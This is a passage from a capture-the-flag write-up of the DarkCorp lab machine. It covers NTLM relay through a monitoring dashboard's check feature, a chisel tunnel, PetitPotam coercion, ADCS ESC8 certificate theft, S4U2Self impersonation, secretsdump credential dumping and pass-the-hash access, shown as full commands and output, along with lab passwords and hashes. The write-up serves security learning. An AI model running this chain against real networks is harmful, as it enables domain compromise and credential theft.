  File "/usr/bin/bloodyad", line 6, in <module>
    sys.exit(main())
             ~~~~^^
  File "/usr/share/bloodyad/lib/python3.14/site-packages/bloodyAD/main.py", line 342, in main
    asyncio.run(amain())
    ~~~~~~~~~~~^^^^^^^^^
  File "/usr/lib/python3.14/asyncio/runners.py", line 205, in run
    return runner.run(main)
           ~~~~~~~~~~^^^^^^
  File "/usr/lib/python3.14/asyncio/runners.py", line 128, in run
    return self._loop.run_until_complete(task)
           ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~^^^^^^
  File "/usr/lib/python3.14/asyncio/base_events.py", line 720, in run_until_complete
    return future.result()
           ~~~~~~~~~~~~~^^
  File "/usr/share/bloodyad/lib/python3.14/site-packages/bloodyAD/main.py", line 272, in amain
    output = await result
             ^^^^^^^^^^^^
  File "/usr/share/bloodyad/lib/python3.14/site-packages/bloodyAD/cli_modules/add.py", line 404, in dnsRecord                                                                                                 
    await ldap.bloodyadd(record_dn, attributes=record_attr)
  File "/usr/share/bloodyad/lib/python3.14/site-packages/bloodyAD/network/ldap.py", line 234, in bloodyadd                                                                                                    
    raise err
badldap.commons.exceptions.LDAPAddException: insufficientAccessRights for DC=DC01UWhRCABBBBBBBBBBBBBBBBBBBBAAAAAJSBA,DC=darkcorp.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=darkcorp,DC=htb (Attr) — Reason:(ERROR_ACCESS_DENIED) Access is denied. 
```

As expected, `victor.r` does not have sufficient rights to add DNS entries either. At this point, both of the two most common prerequisites for an ESC8/Kerberos-relay-style attack are blocked.

#### 13.3 The Breakthrough: Abusing the Monitoring Dashboard's "Check" Feature

> At this point progress stalled: ESC8 could not be chained without a way to join a computer to the domain or write a DNS record pointing at our IP. After exploring several avenues, the monitoring dashboard's `/check` functionality on `http://172.16.20.2:5000/check` was revisited — its job is to perform server-side checks against different host/port combinations to verify whether they are "up." Although `victor.r` is the one who *authenticates to the web panel*, the backend process that actually performs those connectivity checks almost certainly runs as its own service account with its own, potentially much more privileged, LDAP/DNS permissions — the web front-end's identity and the back-end service's identity are not necessarily the same thing.
>
> We already have remote access to `drip.darkcorp.htb`, which does not currently have port `8080` exposed; therefore that port can be reused as the landing point for a port-forward originating on the box running the web application, routed back to our attacking IP. If we get the monitoring dashboard's backend to make a POST "check" request against our own forwarded port, that outbound HTTP request will carry the backend service account's NTLM authentication, which can be captured and relayed with `ntlmrelayx` against the Domain Controller — potentially letting that service account (if it holds the right permissions) add the DNS record we have been unable to add ourselves.

This is the pivotal realization of the whole mid-game: rather than trying to force a privileged identity to authenticate to us directly, the dashboard's own "is this host up?" health-check feature is repurposed as an **SSRF-style authentication trigger**, using a backend service account's credentials as the vehicle for the relay instead of our own.

#### 13.4 Setting Up the Chisel Port Forward

`chisel` is used to expose a port on the compromised `drip` host (reachable from `WEB-01`'s dashboard backend) that actually tunnels back to a listener on our attacking machine. A chisel server is started on the attacker side:

```shell
┌──(kuroshiro㉿playground)-[/opt/Tools]
└─$ ./chisel server --reverse -p 1234
2026/12/19 02:25:43 server: Reverse tunnelling enabled
2026/12/19 02:25:43 server: Fingerprint L7tnuOqYZKC0Gb8WF8TKpj7tOZBZRXty+sVUbgbe+pA=
2026/12/19 02:25:43 server: Listening on http://0.0.0.0:1234
```

The matching chisel client is run from the `ebelford` session on `drip`, forwarding local port `8080` on that box to port `80` on our attacking machine:

```shell
ebelford@drip:/tmp$ ./chisel client 10.10.15.151:1234 8080:0.0.0.0:80
2026/12/19 00:24:52 client: Connecting to ws://10.10.15.151:1234
2026/12/19 00:24:52 client: tun: proxy#8080=>0.0.0.0:80: Listening
2026/12/19 00:24:53 client: Connected (Latency 71.281ms)
```

With the tunnel confirmed working, port 8080 on `drip.darkcorp.htb` now effectively points straight at port 80 on our own Kali box — exactly where `ntlmrelayx` will be listening.

#### 13.5 Relaying the Captured NTLM Authentication to LDAP

`impacket-ntlmrelayx` is started in LDAP relay mode, configured to add a malicious DNS `A` record once a relayed authentication succeeds. Per Microsoft's internal DNS record structure requirements, the record name has to be encoded as `<host><empty CREDENTIAL_TARGET_INFORMATION structure>`.

> In this attack, the relay `target` is the Domain Controller's `LDAP` service, and the DNS entry added will be namespaced under the `DC-01` hostname using the required empty-structure suffix. The tool's embedded HTTP server waits on port 80 for the inbound "check" request that the dashboard backend will make once triggered.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ impacket-ntlmrelayx -t 'ldap://172.16.20.1' --add-dns-record 'dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' '10.10.15.151'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Protocol Client DCSYNC loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client WINRMS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client SMB loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Running in relay mode to single host
[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up RAW Server on port 6666
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up WinRMS (HTTPS) Server on port 5986
[*] Setting up RPC Server on port 135
[*] Multirelay disabled

[*] Servers started, waiting for connections
```

Back in the monitoring dashboard, the host `drip.darkcorp.htb` and port `8080` (the port that was just set up to forward through chisel) are selected and submitted via the **Check!** button, which triggers the backend's server-side request.

> Recall that port `80` on `drip.darkcorp.htb` is already occupied by the original `drip.htb` website, which is exactly why port `8080` — reached through the chisel tunnel — was chosen instead for this redirection.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252F10Ox0G2KHYhSXypbo8TE%252FPasted%2520image%252020261219022911.png%3Falt%3Dmedia%26token%3D862f2952-083c-43a5-a782-6836552a6573&width=768&dpr=3&quality=100&sign=bda3b204e3ae65144162466ee61c3b0e&sv=3)

Checking the `ntlmrelayx` terminal confirms the attack worked: a connection was received and authenticated as `DARKCORP\SVC_ACC` against the Domain Controller's LDAP service, and the crafted DNS record was added successfully.

This confirms that the dashboard's backend process runs under a dedicated service account, `svc_acc`, and that this service account — unlike `victor.r` — does in fact hold sufficient rights to create DNS records.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ impacket-ntlmrelayx -t 'ldap://172.16.20.1' --add-dns-record 'dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA' '10.10.15.151'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Protocol Client DCSYNC loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client WINRMS loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client SMB loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Running in relay mode to single host
[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up RAW Server on port 6666
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up WinRMS (HTTPS) Server on port 5986
[*] Setting up RPC Server on port 135
[*] Multirelay disabled

[*] Servers started, waiting for connections
[*] (HTTP): Client requested path: /
[*] (HTTP): Client requested path: /
[*] (HTTP): Client requested path: /
[*] (HTTP): Connection from 127.0.0.1 controlled, attacking target ldap://172.16.20.1
[*] (HTTP): Client requested path: /
[*] (HTTP): Authenticating connection from DARKCORP/SVC_ACC@127.0.0.1 against ldap://172.16.20.1 SUCCEED [1]
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Enumerating relayed user's privileges. This may take a while on large domains
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Checking if domain already has a `dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA` DNS record
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Domain does not have a `dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA` record!
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Adding `A` record `dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA` pointing to `10.10.15.151` at `DC=dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA,DC=darkcorp.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=darkcorp,DC=htb`
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Added `A` record `dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA`. DON'T FORGET TO CLEANUP (set `dNSTombstoned` to `TRUE`, set `dnsRecord` to a NULL byte)
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Dumping domain info for first time
[*] ldap://DARKCORP/SVC_ACC@172.16.20.1 [1] -> Domain info dumped into lootdir!
```

#### 13.6 Confirming the Root Cause in BloodHound

Returning to the BloodHound graph, `DARKCORP\svc_acc` is found to be a member of the **DnsAdmins** group — this directly explains why it was able to add the DNS record where `victor.r` could not, since `DnsAdmins` membership grants precisely that kind of DNS-zone write access.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FZggbgEPHdrvOncGe0suO%252FPasted%2520image%252020261219023055.png%3Falt%3Dmedia%26token%3D91fde98c-645c-4741-acb7-48baf7a9e24d&width=768&dpr=3&quality=100&sign=4f02bb4c3c7432c11288cbdc9007e5ca&sv=3)

This single pivot — relaying a backend service account's forced authentication into a DNS write — is what finally unblocks the ESC8 path: we now control a DNS name that resolves to our attacker IP, which is exactly the missing ingredient needed to stand up a believable Kerberos-relay target for the next stage.

### 14. ADCS ESC8 via Kerberos Relay and PetitPotam Coercion

#### 14.1 Standing Up the Kerberos Relay Listener

With a DNS record now pointing to our attacker IP, the next step is to actually request a client certificate through the ADCS Web Enrollment endpoint. `krbrelayx` is used for this: it is told to target the ADCS web enrollment path and to request a certificate using the **Machine** template on behalf of `WEB-01$`, consistent with an ESC8-style relay.

```shell
┌──(.env)─(kuroshiro㉿playground)-[~/HTB/DarkCorp/krbbrelayx/krbrelayx]
└─$ python3 krbrelayx.py -t 'https://dc-01.darkcorp.htb/certsrv/certfnsh.asp' --adcs --template Machine -v 'WEB-01$' -dc-ip 172.16.20.1
[*] Protocol Client SMB loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client HTTPS loaded..
[*] Running in attack mode to single host
[*] Running in kerberos relay mode because no credentials were specified.
[*] Setting up SMB Server
[*] Setting up HTTP Server on port 80
[*] Setting up DNS Server

[*] Servers started, waiting for connections
```

#### 14.2 Forcing Authentication with PetitPotam

With the relay listener ready and waiting, the next requirement is to actually force `WEB-01$` (the computer account, not a user) to authenticate to our listener over the DNS name we just registered. This is a classic **coercion** scenario, and `PetitPotam.py` — which abuses the MS-EFSRPC API to trigger outbound authentication from a target machine — is used for it, authenticated as `victor.r`:

```shell
┌──(kuroshiro㉿playground)-[/opt/Tools/PetitPotam]
└─$ python3 PetitPotam.py -u 'victor.r' -p 'victor1gustavo@#' -d darkcorp.htb 'dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA' 172.16.20.2
/opt/Tools/PetitPotam/PetitPotam.py:23: SyntaxWarning: "\ " is an invalid escape sequence. Such sequences will not work in the future. Did you mean "\\ "? A raw string is also an option.
  | _ \   ___    | |_     (_)    | |_     | _ \   ___    | |_    __ _    _ __

                                                                                               
              ___            _        _      _        ___            _                     
             | _ \   ___    | |_     (_)    | |_     | _ \   ___    | |_    __ _    _ __   
             |  _/  / -_)   |  _|    | |    |  _|    |  _/  / _ \   |  _|  / _` |  | '  \  
            _|_|_   \___|   _\__|   _|_|_   _\__|   _|_|_   \___/   _\__|  \__,_|  |_|_|_| 
          _| """ |_|"""""|_|"""""|_|"""""|_|"""""|_| """ |_|"""""|_|"""""|_|"""""|_|"""""| 
          "`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-' 
                                         
              PoC to elicit machine account authentication via some MS-EFSRPC functions
                                      by topotam (@topotam77)
      
                     Inspired by @tifkin_ & @elad_shamir previous work on MS-RPRN



Trying pipe lsarpc
[-] Connecting to ncacn_np:172.16.20.2[\PIPE\lsarpc]
[+] Connected!
[+] Binding to c681d488-d850-11d0-8c52-00c04fd90f7e
[+] Successfully bound!
[-] Sending EfsRpcOpenFileRaw!
[-] Got RPC_ACCESS_DENIED!! EfsRpcOpenFileRaw is probably PATCHED!
[+] OK! Using unpatched function!
[-] Sending EfsRpcEncryptFileSrv!
[+] Got expected ERROR_BAD_NETPATH exception!!
[+] Attack worked!
```

The `ERROR_BAD_NETPATH` exception is actually the expected, successful outcome for this coercion technique — it simply means `WEB-01$` tried to reach back out to the (fake) UNC path we supplied, which is precisely the authentication attempt `krbrelayx` is waiting to intercept.

#### 14.3 Capturing the Relayed Certificate

Switching back to the `krbrelayx` terminal confirms the coercion worked exactly as intended: the relay captured the connection, successfully requested a certificate using the `Machine` template, and wrote out a usable PFX file for `WEB-01$`.

```shell
┌──(.env)─(kuroshiro㉿playground)-[~/HTB/DarkCorp/krbbrelayx/krbrelayx]
└─$ python3 krbrelayx.py -t 'https://dc-01.darkcorp.htb/certsrv/certfnsh.asp' --adcs --template Machine -v 'WEB-01$' -dc-ip 172.16.20.1
[*] Protocol Client SMB loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Running in attack mode to single host
[*] Running in kerberos relay mode because no credentials were specified.
[*] Setting up SMB Server
[*] Setting up HTTP Server on port 80
[*] Setting up DNS Server

[*] Servers started, waiting for connections
[*] SMBD: Received connection from 10.129.232.7
[*] HTTP server returned status code 200, treating as a successful login
[*] SMBD: Received connection from 10.129.232.7
[*] Using template name: Machine
[*] Generating CSR...
[*] CSR generated!
[*] Getting certificate...
[*] HTTP server returned status code 200, treating as a successful login
[*] GOT CERTIFICATE! ID 6
[*] Writing PKCS#12 certificate to ./WEB-01.pfx
[*] Certificate successfully written to file
[*] Skipping user WEB-01$ since attack was already performed
```

#### 14.4 Converting the Certificate into an NTLM Hash

The newly obtained `WEB-01.pfx` certificate can itself be used to authenticate as `WEB-01$` via Kerberos PKINIT, but to make it usable with a broader range of tools (including Pass-the-Hash workflows later), `certipy-ad auth` is used to exchange the certificate for a Kerberos TGT and then recover the account's NTLM hash via `U2U`/PAC retrieval.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ certipy-ad auth -pfx WEB-01.pfx -dc-ip 172.16.20.1 -ns 172.16.20.1 
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'WEB-01.darkcorp.htb'
[*]     Security Extension SID: 'S-1-5-21-3432610366-2163336488-3604236847-20601'
[*] Using principal: 'web-01$@darkcorp.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'web-01.ccache'
[*] Wrote credential cache to 'web-01.ccache'
[*] Trying to retrieve NT hash for 'web-01$'
[*] Got hash for 'web-01$@darkcorp.htb': aad3b435b51404eeaad3b435b51404ee:8f33c7fc7ff515c1f358e488fbb8b675
```

The NTLM hash for the `WEB-01$` computer account is now in hand. A quick sanity check against LDAP confirms it authenticates correctly:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc ldap 172.16.20.1 -u 'WEB-01$' -H '8f33c7fc7ff515c1f358e488fbb8b675'
LDAP        172.16.20.1     389    DC-01            [*] Windows Server 2022 Build 20348 (name:DC-01) (domain:darkcorp.htb) (signing:None) (channel binding:Never) 
LDAP        172.16.20.1     389    DC-01            [+] darkcorp.htb\WEB-01$:8f33c7fc7ff515c1f358e488fbb8b675
```

### 15. From Computer-Account Credentials to Local Administrator via S4U2Self

#### 15.1 Why a Machine Account Hash Alone Isn't Enough

Having `WEB-01$`'s credentials is progress, but it does not, by itself, grant an interactive or administrative session on `WEB-01`. Computer/machine accounts do not get local administrator rights to themselves over the network purely by virtue of knowing their own password hash. The standard way around this is the **S4U2Self** Kerberos extension (service-for-user-to-self), which lets a service request a usable service ticket *impersonating any other user* — in this case, `Administrator` — for a service running on that same machine. Since `WEB-01$` inherently trusts tickets issued for its own services, this technique effectively lets us mint ourselves a ticket as if we were the local Administrator, without ever knowing the real Administrator password.

#### 15.2 Requesting an Impersonated Service Ticket

`impacket-getST` is used to perform the S4U2Self request, impersonating `Administrator` and requesting a ticket for the `cifs` service on `WEB-01`:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ impacket-getST 'darkcorp.htb/WEB-01$' -hashes aad3b435b51404eeaad3b435b51404ee:8f33c7fc7ff515c1f358e488fbb8b675 -self -altservice 'cifs/web-01.darkcorp.htb' -dc-ip 172.16.20.1 -impersonate Administrator
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Changing service from WEB-01$@DARKCORP.HTB to cifs/web-01.darkcorp.htb@DARKCORP.HTB
[*] Saving ticket in Administrator@cifs_web-01.darkcorp.htb@DARKCORP.HTB.ccache

┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ export KRB5CCNAME=$(pwd)/'Administrator@cifs_web-01.darkcorp.htb@DARKCORP.HTB.ccache'
```

The resulting Kerberos ticket cache is exported into the `KRB5CCNAME` environment variable so that subsequent Kerberos-aware tools automatically pick it up for authentication.

#### 15.3 Dumping Local Secrets (Local DCSync-style Dump)

With a valid `cifs/` service ticket for the local Administrator in hand, `impacket-secretsdump` is used against `WEB-01` to extract the local SAM database and LSA secrets, effectively a remote registry dump of everything an Administrator-level session can normally access locally.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ impacket-secretsdump -k web-01.darkcorp.htb
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x4cf6d0e998d53752d088e233abb4bed6
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:88d84ec08dad123eb04a060a74053f21:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
DARKCORP.HTB/svc_acc:$DCC2$10240#svc_acc#3a5485946a63220d3c4b118b36361dbb: (2026-12-19 05:55:36+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
darkcorp\WEB-01$:plain_password_hex:4100520044006c002600710072005a00640022007400230061003d004f00520063005e006b006e004f005d00270034004b0041003a003900390074006200320031006a0040005a004f004f005c004b003b00760075006600210063004f0075002f003c0072005d0043004c004a005800250075006c002d00440064005f006b00380038002c00270049002c0046004000680027003b004500200021003b0042004d005f0064003b0066002300700068005500440069002f0054002300320022005f004c0056004c003c0049006f002600480076002c005d00610034005500470077004a0076005f003400740054004800
darkcorp\WEB-01$:aad3b435b51404eeaad3b435b51404ee:8f33c7fc7ff515c1f358e488fbb8b675:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x1004cecdc9b33080d25a4a29126d4590eb555c5f
dpapi_userkey:0x7f3f9f871ea1dafaea01ae4ccf6e3f7ee535e472
[*] NL$KM 
 0000   DD C9 21 14 B9 23 69 1B  D8 BE FD 57 6B 3C 3E E1   ..!..#i....Wk<>.
 0010   9D 3D 3F 74 82 AF 75 33  FD 74 61 6E B7 24 55 AF   .=?t..u3.tan.$U.
 0020   6F 61 A0 BC 2B 2A 86 CF  6E EC E0 D3 37 98 FE E5   oa..+*..n...7...
 0030   14 54 7D A9 A6 45 19 37  F1 20 24 4B 18 43 19 72   .T}..E.7. $K.C.r
NL$KM:ddc92114b923691bd8befd576b3c3ee19d3d3f7482af7533fd74616eb72455af6f61a0bc2b2a86cf6eece0d33798fee514547da9a6451937f120244b18431972
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
```

This dump yields the local `Administrator` account's NTLM hash (`88d84ec08dad123eb04a060a74053f21`) on `WEB-01`, plus a cached domain logon hash for `svc_acc` and the machine's DPAPI system keys (which will become relevant again later when decrypting DPAPI-protected secrets).

#### 15.4 Logging in as Local Administrator via Pass-the-Hash

With the Administrator NTLM hash recovered, `evil-winrm` is used to authenticate directly via Pass-the-Hash, bypassing the need to ever know the plaintext password.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ evil-winrm -i web-01 -u administrator -H 88d84ec08dad123eb04a060a74053f21 
                                        
Evil-WinRM shell v4.1
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline                                                                                                  
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion                                                                                                             
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

This completes the first major milestone on the Windows side of the engagement: a full administrative shell on `WEB-01`. The `user.txt` flag is retrieved from the Administrator's Desktop:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat user.txt
8a7de432b0d18190ed588696a3b439e4
```

### 16. Post-Exploitation on WEB-01

#### 16.1 Initial File-System Enumeration

With Administrator access confirmed, the Administrator's profile directory is listed recursively to look for anything unusual beyond the standard folder layout.

```powershell
*Evil-WinRM* PS C:\Users\Administrator> tree /f .
Folder PATH listing
Volume serial number is 00000237 E2B2:45D5
C:\USERS\ADMINISTRATOR
¦   HTB-Stability.exe
¦
+---3D Objects
+---Contacts
+---Desktop
¦       user.txt
¦
+---Documents
¦   +---cleanup
¦   ¦       cleanup.ps1
¦   ¦
¦   +---WindowsPowerShell
¦       +---Scripts
¦           +---InstalledScriptInfos
+---Downloads
+---Favorites
+---Links
+---Music
+---Pictures
+---Saved Games
+---Searches
+---Videos
```

Two artifacts stand out immediately: a custom `HTB-Stability.exe` binary sitting directly in the profile root, and a `cleanup.ps1` PowerShell script tucked away in `Documents\cleanup`. Neither of these is a stock Windows file, so both are investigated.

#### 16.2 Reviewing `cleanup.ps1`

```powershell
*Evil-WinRM* PS C:\Users\Administrator> cat C:\Users\Administrator\Documents\cleanup\cleanup.ps1
$service = Get-Service -Name "w3svc"
if ($service.Status -ne "Running") {
        Restart-Service -Name "w3svc"
}
```

The script's logic is simple and benign on its face: it checks whether the IIS World Wide Web Publishing Service (`w3svc`) is running, and restarts it if it has stopped. Its existence, however, strongly implies some kind of automated scheduling is keeping the web application alive — which raises the question of what account context that automation runs under.

#### 16.3 Testing the Mystery Binary

```powershell
*Evil-WinRM* PS C:\Users\Administrator> .\HTB-Stability.exe
ATTN: This is not part of the path and only serves as a stability purpose
```

The binary simply prints a self-description and exits; it does not reveal any credentials or obviously exploitable behavior on its own, but — combined with `cleanup.ps1` — the overall "stability/cleanup automation" theme suggests both files are driven by Scheduled Tasks, and that those tasks likely run under a privileged or at least *stored-credential* context.

#### 16.4 Enumerating Scheduled Tasks

Working on that hypothesis, every enabled scheduled task with a defined action is dumped in a single PowerShell one-liner, correlating the task's configured run-as user, privilege level, trigger type, and command:

```powershell
*Evil-WinRM* PS C:\Users\Administrator> Get-ScheduledTask | Where-Object {$_.State -ne 'Disabled' -and $_.Actions} | ForEach-Object {$t=$_; $_.Actions | ForEach-Object {[pscustomobject]@{Task=$t.TaskName; User=$t.Principal.UserId; RunAs=$t.Principal.RunLevel; Trigger=($t.Triggers | ForEach-Object {$_.CimClass.CimClassName -replace 'MSFT_Task',''}) -join ','; Command=("$($_.Execute) $($_.Arguments)").Trim()}}} | Format-Table -AutoSize

Task                                              User              RunAs Trigger                                                                 Command
----                                              ----              ----- -------                                                                 -------
CleanupScript                                     Administrator   Limited DailyTrigger                                                            powershell.exe -File "C:\Users\Administrator\Documents\cleanup\cleanup.ps1" -NoProfile -WindowStyle ...
HTB-Stability                                     SYSTEM          Limited EventTrigger                                                            C:\Users\Administrator\HTB-Stability.exe restore
.NET Framework NGEN v4.0.30319                    SYSTEM          Limited
.NET Framework NGEN v4.0.30319 64                 SYSTEM          Limited
AD RMS Rights Policy Template Management (Manual)                 Limited LogonTrigger
EDP Policy Manager                                LOCAL SERVICE   Limited Trigger,Trigger
SystemTask                                        SYSTEM          Limited Trigger,RegistrationTrigger,BootTrigger
UserTask                                                          Limited Trigger,RegistrationTrigger,LogonTrigger,EventTrigger
UserTask-Roam                                                     Limited SessionStateChangeTrigger,SessionStateChangeTrigger
ProactiveScan                                     SYSTEM          Limited
SyspartRepair                                     SYSTEM          Limited Trigger                                                                 %windir%\system32\bcdboot.exe %windir% /sysrepair
Consolidator                                      SYSTEM          Limited TimeTrigger                                                             %SystemRoot%\System32\wsqmcons.exe
Data Integrity Check And Scan                     SYSTEM          Highest DailyTrigger,BootTrigger
Data Integrity Scan                               SYSTEM          Highest
Data Integrity Scan for Crash Recovery            SYSTEM          Highest Trigger
ScheduledDefrag                                   SYSTEM          Highest                                                                         %windir%\system32\defrag.exe -c -h -k -g -$
Device                                            SYSTEM          Limited TimeTrigger,Trigger                                                     %windir%\system32\devicecensus.exe SystemCxt
Device User                                                       Limited LogonTrigger                                                            %windir%\system32\devicecensus.exe UserCxt
MDMMaintenenceTask                                SYSTEM          Limited LogonTrigger                                                            %windir%\system32\MDMAgent.exe
ExploitGuard MDM policy Refresh                   SYSTEM          Limited Trigger,Trigger,BootTrigger
ReconcileFeatures                                 SYSTEM          Limited Trigger,Trigger,Trigger,Trigger,Trigger
UsageDataFlushing                                 SYSTEM          Limited Trigger,Trigger,Trigger
UsageDataReporting                                SYSTEM          Limited
RefreshCache                                      SYSTEM          Limited TimeTrigger,Trigger
LPRemove                                          SYSTEM          Highest                                                                         %windir%\system32\lpremove.exe
GatherNetworkInfo                                                 Highest                                                                         %windir%\system32\gatherNetworkInfo.vbs
Secure-Boot-Update                                SYSTEM          Limited Trigger
Sqm-Tasks                                         SYSTEM          Limited
Device Install Group Policy                       SYSTEM          Highest Trigger
Device Install Reboot Required                                    Highest Trigger,LogonTrigger
Sysprep Generalize Drivers                        SYSTEM          Limited                                                                         %SystemRoot%\System32\drvinst.exe 6
RegIdleBackup                                     SYSTEM          Limited
CleanupOldPerfLogs                                SYSTEM          Limited                                                                         %systemroot%\system32\cscript.exe /B /nologo %systemroot%\system32\calluxxprovider.vbs $(Arg0) $(Arg...
StartComponentCleanup                             SYSTEM          Highest
CreateObjectTask                                  SYSTEM          Limited
UpdateUserPictureTask                                             Limited Trigger
Configuration                                     SYSTEM          Highest BootTrigger                                                             %systemroot%\system32\cmd.exe /d /c %systemroot%\system32\silcollector.cmd configure
SvcRestartTask                                    NETWORK SERVICE Limited DailyTrigger
SpaceAgentTask                                    SYSTEM          Highest BootTrigger,Trigger                                                     %windir%\system32\SpaceAgent.exe
SpaceManagerTask                                  SYSTEM          Highest BootTrigger,Trigger                                                     %windir%\system32\spaceman.exe /Work
MaintenanceTasks                                  SYSTEM          Limited                                                                         %windir%\system32\rundll32.exe %windir%\system32\Windows.StateRepositoryClient.dll,StateRepositoryDo...
Storage Tiers Management Initialization           SYSTEM          Highest Trigger
MsCtfMonitor                                                      Limited LogonTrigger
SynchronizeTime                                   LOCAL SERVICE   Highest                                                                         %windir%\system32\sc.exe start w32time task_started
SynchronizeTimeZone                               SYSTEM          Highest                                                                         %windir%\system32\tzsync.exe
Tpm-HASCertRetr                                   SYSTEM          Limited Trigger
Tpm-Maintenance                                   SYSTEM          Limited Trigger,Trigger,Trigger,Trigger
Report policies                                   SYSTEM          Limited Trigger,Trigger                                                         %systemroot%\system32\usoclient.exe ReportPolicies
Schedule Scan                                     SYSTEM          Limited TimeTrigger                                                             %systemroot%\system32\usoclient.exe StartScan
Schedule Scan Static Task                         SYSTEM          Limited Trigger,Trigger,Trigger,Trigger,EventTrigger                            %systemroot%\system32\usoclient.exe StartScan
USO_UxBroker                                      SYSTEM          Limited Trigger,DailyTrigger                                                    %systemroot%\system32\MusNotification.exe
UUS Failover Task                                 SYSTEM          Limited Trigger                                                                 %systemroot%\system32\failover.exe
ResolutionHost                                                    Highest
Windows Defender Cache Maintenance                SYSTEM          Highest                                                                         C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe -IdleTask -TaskName ...
